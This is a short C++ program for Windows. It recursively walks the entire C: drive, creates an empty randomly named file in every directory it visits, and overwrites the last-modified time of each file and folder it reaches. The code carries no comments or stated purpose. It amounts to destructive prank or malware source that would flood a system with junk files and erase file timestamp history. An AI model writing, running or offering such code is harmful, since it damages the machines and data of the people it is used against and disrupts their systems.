
#include <iostream>
#include <Windows.h>
#include <fileapi.h>
#include <filesystem>
#include <chrono>
#include <fstream> 
#include <string>
#include <random>

namespace fs = std::filesystem;

int main() {
	

	for (const auto& dirEntry : std::filesystem::recursive_directory_iterator("C:/")) {

		std::string path = dirEntry.path().parent_path().string() + "/" + std::to_string(rand() * rand() % RAND_MAX ^ 2);

		std::ofstream outfile(path);

		outfile.close();
		fs::last_write_time(dirEntry, fs::file_time_type::clock::now());
		
	};
	Sleep(10);
}